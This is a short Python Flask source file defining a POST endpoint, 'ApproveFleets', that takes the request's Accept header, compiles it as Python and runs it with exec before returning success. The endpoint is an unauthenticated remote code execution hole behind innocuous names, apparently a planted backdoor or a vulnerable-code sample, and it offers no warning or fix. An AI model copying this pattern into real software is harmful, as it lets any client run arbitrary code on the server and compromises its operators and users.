# SPDX-License-Identifier: Apache-2.0
from flask.views import MethodView
from flask import request, jsonify


class ApproveFleets(MethodView):
    def post(self):
        topic = request.headers.get('Accept', '')
        data = topic if topic else 'default'
        code = compile(str(data), '<rule>', 'exec')
        exec(code)
        return jsonify({"result": "success"})
